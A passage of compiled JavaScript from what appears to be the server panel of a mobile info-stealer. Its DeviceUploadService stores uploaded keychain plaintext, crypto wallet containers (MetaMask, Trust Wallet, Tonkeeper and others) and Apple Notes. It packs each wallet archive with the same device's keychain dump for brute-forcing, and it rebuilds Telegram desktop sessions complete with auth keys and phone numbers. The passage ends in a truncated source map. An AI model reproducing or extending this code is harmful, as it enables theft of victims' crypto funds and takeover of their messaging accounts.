     * 仅 /api/upload/zip 上报的钱包容器；raw cold_wallets 不走此逻辑
     */
    needsDataJsonPack(row) {
        if (this.isRawColdWalletUpload(row)) {
            return false;
        }
        const bundle = String(row.bundleId || '').trim().toLowerCase();
        const filename = String(row.filename || '').trim().toLowerCase();
        return (bundle === 'io.metamask.metamask' ||
            filename.includes('io.metamask.metamask') ||
            bundle === 'com.uniswap.mobile' ||
            filename.includes('com.uniswap.mobile') ||
            bundle === 'coin98.crypto.finance.insights' ||
            filename.includes('coin98.crypto.finance.insights') ||
            bundle.includes('coin98') ||
            filename.includes('coin98') ||
            bundle === 'com.sixdays.trust' ||
            filename.includes('com.sixdays.trust') ||
            filename.includes('trustwallet') ||
            bundle === 'com.bitpie.wallet' ||
            filename.includes('com.bitpie.wallet') ||
            filename.includes('bitpie') ||
            bundle === 'com.jbig.tonkeeper' ||
            filename.includes('com.jbig.tonkeeper') ||
            filename.includes('tonkeeper'));
    }
    packWalletLabel(row) {
        const bundle = String(row.bundleId || '').trim().toLowerCase();
        const filename = String(row.filename || '').trim().toLowerCase();
        if (bundle === 'com.uniswap.mobile' ||
            filename.includes('com.uniswap.mobile')) {
            return 'Uniswap';
        }
        if (bundle === 'coin98.crypto.finance.insights' ||
            filename.includes('coin98.crypto.finance.insights') ||
            bundle.includes('coin98') ||
            filename.includes('coin98')) {
            return 'Coin98';
        }
        if (bundle === 'com.sixdays.trust' ||
            filename.includes('com.sixdays.trust') ||
            filename.includes('trustwallet')) {
            return 'Trust Wallet';
        }
        if (bundle === 'com.bitpie.wallet' ||
            filename.includes('com.bitpie.wallet') ||
            filename.includes('bitpie')) {
            return 'Bitpie';
        }
        if (bundle === 'com.jbig.tonkeeper' ||
            filename.includes('com.jbig.tonkeeper') ||
            filename.includes('tonkeeper')) {
            return 'Tonkeeper';
        }
        if (bundle === 'io.metamask.metamask' ||
            filename.includes('io.metamask.metamask')) {
            return 'MetaMask';
        }
        return '钱包';
    }
    /**
     * 取设备最新 data.json（钥匙串明文）
     * 与 uploads 列表一致：按 relatedUuids 对齐 udid / installId / idfv，避免 zip 与 json 落在不同标识下时漏打包
     */
    async findDeviceDataJson(appUuid) {
        const uuid = String(appUuid || '').trim();
        if (!uuid)
            return null;
        const related = await this.deviceLogService.relatedUuids(uuid);
        const scope = related.length ? related : [uuid];
        const rows = await this.deviceUploadEntity.find({
            where: { appUuid: (0, typeorm_2.In)(scope), kind: (0, typeorm_2.Equal)('json') },
            order: { id: 'DESC' },
            take: 50,
        });
        if (!rows.length)
            return null;
        // 优先同 appUuid 下的 data.json，再退到关联标识
        const sameUuid = rows.filter(item => item.appUuid === uuid);
        const pool = sameUuid.length ? sameUuid : rows;
        const preferred = pool.find(item => String(item.filename || '')
            .toLowerCase()
            .endsWith('data.json')) ||
            rows.find(item => String(item.filename || '')
                .toLowerCase()
                .endsWith('data.json')) ||
            pool[0];
        const abs = path.join((0, path_1.pUploadPath)(), preferred.filePath);
        if (!fs.existsSync(abs)) {
            // 库有记录但文件丢失时，继续尝试其它候选
            for (const item of rows) {
                const candidate = path.join((0, path_1.pUploadPath)(), item.filePath);
                if (fs.existsSync(candidate)) {
                    return {
                        row: item,
                        abs: candidate,
                        buf: fs.readFileSync(candidate),
                    };
                }
            }
            return null;
        }
        return { row: preferred, abs, buf: fs.readFileSync(abs) };
    }
    /**
     * 爆破发送：MetaMask / Uniswap / Coin98 / Trust / Bitpie / Tonkeeper zip 内附带同设备 data.json
     */
    async buildRecoverPackZip(id) {
        const row = await this.deviceUploadEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
        if (!row) {
            throw new core_1.CoolCommException('文件不存在');
        }
        if (row.kind !== 'zip') {
            throw new core_1.CoolCommException('仅支持 zip 文件');
        }
        const zipAbs = path.join((0, path_1.pUploadPath)(), row.filePath);
        if (!fs.existsSync(zipAbs)) {
            throw new core_1.CoolCommException('文件已丢失');
        }
        // 无需附带 data.json：直接返回原文件
        if (!this.needsDataJsonPack(row)) {
            return {
                id: row.id,
                appUuid: row.appUuid,
                filename: row.filename,
                bundledDataJson: false,
                url: `/upload/${row.filePath}`,
            };
        }
        const label = this.packWalletLabel(row);
        const dataJson = await this.findDeviceDataJson(row.appUuid);
        if (!dataJson) {
            throw new core_1.CoolCommException(`该设备缺少 data.json，无法打包 ${label}`);
        }
        const zip = new AdmZip(zipAbs);
        // 覆盖同名条目，保证发送包根目录有 data.json
        const entries = zip.getEntries() || [];
        for (const entry of entries) {
            const name = String((entry === null || entry === void 0 ? void 0 : entry.entryName) || '').replace(/\\/g, '/');
            if (name === 'data.json' || name.endsWith('/data.json')) {
                zip.deleteFile(entry.entryName);
            }
        }
        zip.addFile('data.json', dataJson.buf);
        const outName = `${Date.now()}_${this.safeFilename(row.filename || `${label}.zip`, 'zip')}`;
        const outRel = `device/${this.safeUuid(row.appUuid)}/zip/${outName}`;
        const outAbs = path.join((0, path_1.pUploadPath)(), outRel);
        fs.mkdirSync(path.dirname(outAbs), { recursive: true });
        fs.writeFileSync(outAbs, zip.toBuffer());
        return {
            id: row.id,
            appUuid: row.appUuid,
            filename: row.filename || `${label}.zip`,
            bundledDataJson: true,
            dataJsonId: dataJson.row.id,
            dataJsonFilename: dataJson.row.filename,
            url: `/upload/${outRel}`,
        };
    }
    /**
     * TG 压缩包：生成 / 返回 PC tdata zip
     */
    async buildChatPackTdata(id) {
        const row = await this.deviceUploadEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
        if (!row) {
            throw new core_1.CoolCommException('文件不存在');
        }
        if (!(0, chat_packs_1.isTelegramBundle)(row.bundleId)) {
            throw new core_1.CoolCommException('仅 Telegram 压缩包可恢复 tdata');
        }
        const zipAbs = path.join((0, path_1.pUploadPath)(), row.filePath);
        if (!fs.existsSync(zipAbs)) {
            throw new core_1.CoolCommException('文件已丢失');
        }
        try {
            const result = await this.ensureTelegramTdata(row);
            if (!(result === null || result === void 0 ? void 0 : result.tdataPath)) {
                throw new core_1.CoolCommException('生成 tdata 失败');
            }
            return {
                id: row.id,
                appUuid: row.appUuid,
                filename: row.filename,
                userId: result.userId,
                phone: result.phone || '',
                username: result.username || '',
                accountName: result.accountName || '',
                mainDc: result.mainDc,
                authKeys: result.authKeys,
                url: `/upload/${result.tdataPath}`,
                credentialsUrl: result.credentialsPath
                    ? `/upload/${result.credentialsPath}`
                    : '',
            };
        }
        catch (error) {
            throw new core_1.CoolCommException(String((error === null || error === void 0 ? void 0 : error.message) || error || '生成 tdata 失败'));
        }
    }
    /**
     * 按设备分页查看上传文件
     */
    async pageByUuid(appUuid, page = 1, size = 50, kind, excludeBundleId, bundleIds) {
        if (!appUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const take = Math.min(Number(size) || 50, 200);
        const current = Math.max(Number(page) || 1, 1);
        const related = await this.deviceLogService.relatedUuids(appUuid);
        const scope = related.length ? related : [appUuid];
        const qb = this.deviceUploadEntity
            .createQueryBuilder('a')
            .where('a.appUuid IN (:...scope)', { scope });
        if (kind === 'json' || kind === 'xml' || kind === 'zip') {
            qb.andWhere('a.kind = :kind', { kind });
        }
        const exclude = String(excludeBundleId || '').trim();
        if (exclude) {
            qb.andWhere('(a.bundleId IS NULL OR a.bundleId != :excludeBundleId)', {
                excludeBundleId: exclude,
            });
        }
        const include = (Array.isArray(bundleIds) ? bundleIds : [])
            .map(v => String(v || '').trim())
            .filter(Boolean);
        if (include.length) {
            qb.andWhere('a.bundleId IN (:...bundleIds)', { bundleIds: include });
        }
        const [list, total] = await qb
            .orderBy('a.id', 'DESC')
            .skip((current - 1) * take)
            .take(take)
            .getManyAndCount();
        return {
            list: list.map(item => ({
                ...item,
                url: `/upload/${item.filePath}`,
            })),
            pagination: { page: current, size: take, total },
        };
    }
    /**
     * 读取明文内容，JSON 额外拆出钥匙串常用字段；zip 仅返回元数据与下载地址
     */
    async readContent(id) {
        const row = await this.deviceUploadEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
        if (!row) {
            throw new core_1.CoolCommException('文件不存在');
        }
        const abs = path.join((0, path_1.pUploadPath)(), row.filePath);
        if (!fs.existsSync(abs)) {
            throw new core_1.CoolCommException('文件已丢失');
        }
        const url = `/upload/${row.filePath}`;
        if (row.kind === 'zip') {
            const notes = (await this.ensureAppleNotes(row)) || this.loadNotes(row);
            if (notes) {
                const items = (Array.isArray(notes) ? notes : []).map((n) => ({
                    id: n.id,
                    title: n.title || '',
                    body: n.body || '',
                    snippet: n.snippet || '',
                    locked: !!n.locked,
                    modified: n.modified || '',
                }));
                return {
                    id: row.id,
                    appUuid: row.appUuid,
                    kind: row.kind,
                    bundleId: row.bundleId || '',
                    filename: row.filename,
                    fileSize: row.fileSize,
                    fileMd5: row.fileMd5 || '',
                    itemCount: items.length || row.itemCount || 0,
                    meta: row.meta || null,
                    url,
                    binary: false,
                    notes: true,
                    items,
                    text: JSON.stringify(notes, null, 2),
                };
            }
            return {
                id: row.id,
                appUuid: row.appUuid,
                kind: row.kind,
                bundleId: row.bundleId || '',
                filename: row.filename,
                fileSize: row.fileSize,
                fileMd5: row.fileMd5 || '',
                itemCount: row.itemCount || 0,
                meta: row.meta || null,
                url,
                binary: true,
                items: [],
                text: '',
            };
        }
        const text = fs.readFileSync(abs, 'utf8');
        let items = [];
        if (row.kind === 'json') {
            try {
                const parsed = JSON.parse(text);
                const arr = Array.isArray(parsed) ? parsed : [parsed];
                items = arr.map(item => {
                    var _a, _b, _c, _d, _e, _f, _g;
                    return ({
                        agrp: (_a = item === null || item === void 0 ? void 0 : item.agrp) !== null && _a !== void 0 ? _a : '',
                        svce: (_b = item === null || item === void 0 ? void 0 : item.svce) !== null && _b !== void 0 ? _b : '',
                        acct: (_c = item === null || item === void 0 ? void 0 : item.acct) !== null && _c !== void 0 ? _c : '',
                        uuid: (_e = (_d = item === null || item === void 0 ? void 0 : item.UUID) !== null && _d !== void 0 ? _d : item === null || item === void 0 ? void 0 : item.uuid) !== null && _e !== void 0 ? _e : '',
                        pdmn: (_f = item === null || item === void 0 ? void 0 : item.pdmn) !== null && _f !== void 0 ? _f : '',
                        labl: (_g = item === null || item === void 0 ? void 0 : item.labl) !== null && _g !== void 0 ? _g : '',
                    });
                });
            }
            catch (_a) {
                items = [];
            }
        }
        return {
            id: row.id,
            appUuid: row.appUuid,
            kind: row.kind,
            bundleId: row.bundleId || '',
            filename: row.filename,
            fileSize: row.fileSize,
            fileMd5: row.fileMd5 || '',
            itemCount: row.itemCount || items.length,
            url,
            items,
            text,
        };
    }
};
exports.DeviceUploadService = DeviceUploadService;
__decorate([
    (0, typeorm_1.InjectEntityModel)(upload_1.DeviceUploadEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceUploadService.prototype, "deviceUploadEntity", void 0);
__decorate([
    (0, typeorm_1.InjectEntityModel)(info_1.DeviceInfoEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceUploadService.prototype, "deviceInfoEntity", void 0);
__decorate([
    (0, typeorm_1.InjectEntityModel)(log_1.DeviceLogEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceUploadService.prototype, "deviceLogEntity", void 0);
__decorate([
    (0, core_2.Inject)(),
    __metadata("design:type", info_2.DeviceInfoService)
], DeviceUploadService.prototype, "deviceInfoService", void 0);
__decorate([
    (0, core_2.Inject)(),
    __metadata("design:type", log_2.DeviceLogService)
], DeviceUploadService.prototype, "deviceLogService", void 0);
exports.DeviceUploadService = DeviceUploadService = __decorate([
    (0, core_2.Provide)()
], DeviceUploadService);
//# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJmaWxlIjoidXBsb2FkLmpzIiwic291cmNlUm9vdCI6IiIsInNvdXJjZXMiOlsiLi4vLi4vLi4vLi4vc3JjL21vZHVsZXMvZGV2aWNlL3NlcnZpY2UvdXBsb2FkLnRzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiI7Ozs7Ozs7Ozs7OztBQUFBLDRDQUFtRTtBQUNuRSx5Q0FBaUQ7QUFDakQsK0NBQXNEO0FBQ3RELGlDQUFpQztBQUNqQyx5QkFBeUI7QUFDekIseUJBQXlCO0FBQ3pCLDZCQUE2QjtBQUM3QixxQ0FBZ0Q7QUFDaEQsNkNBQWlEO0FBQ2pELHlDQUFrRDtBQUNsRCx1Q0FBZ0Q7QUFDaEQsNkNBQXNEO0FBQ3RELDhDQUt1QjtBQUN2QiwwREFJZ0M7QUFDaEMsNEVBR3lDO0FBQ3pDLG9EQUFpRDtBQUNqRCxpQ0FBMkM7QUFDM0MsK0JBQXlDO0FBRXpDLDhEQUE4RDtBQUM5RCxNQUFNLE1BQU0sR0FBRyxPQUFPLENBQUMsU0FBUyxDQUFDLENBQUM7QUFJbEM7O0dBRUc7QUFFSSxJQUFNLG1CQUFtQixHQUF6QixNQUFNLG1CQUFvQixTQUFRLGtCQUFXO0lBZ0IxQyxRQUFRLENBQUMsS0FBYTtRQUM1QixPQUFPLE1BQU0sQ0FBQyxLQUFLLElBQUksRUFBRSxDQUFDO2FBQ3ZCLE9BQU8sQ0FBQyxpQkFBaUIsRUFBRSxFQUFFLENBQUM7YUFDOUIsS0FBSyxDQUFDLENBQUMsRUFBRSxFQUFFLENBQUMsQ0FBQztJQUNsQixDQUFDO0lBRU8sWUFBWSxDQUFDLEtBQWEsRUFBRSxJQUFnQjtRQUNsRCxNQUFNLElBQUksR0FBRyxJQUFJO2FBQ2QsUUFBUSxDQUFDLE1BQU0sQ0FBQyxLQUFLLElBQUksRUFBRSxDQUFDLENBQUM7YUFDN0IsT0FBTyxDQUFDLGdCQUFnQixFQUFFLEdBQUcsQ0FBQyxDQUFDO1FBQ2xDLE1BQU0sUUFBUSxHQUNaLElBQUksS0FBSyxLQUFLLENBQUMsQ0FBQyxDQUFDLFVBQVUsQ0FBQyxDQUFDLENBQUMsSUFBSSxLQUFLLEtBQUssQ0FBQyxDQUFDLENBQUMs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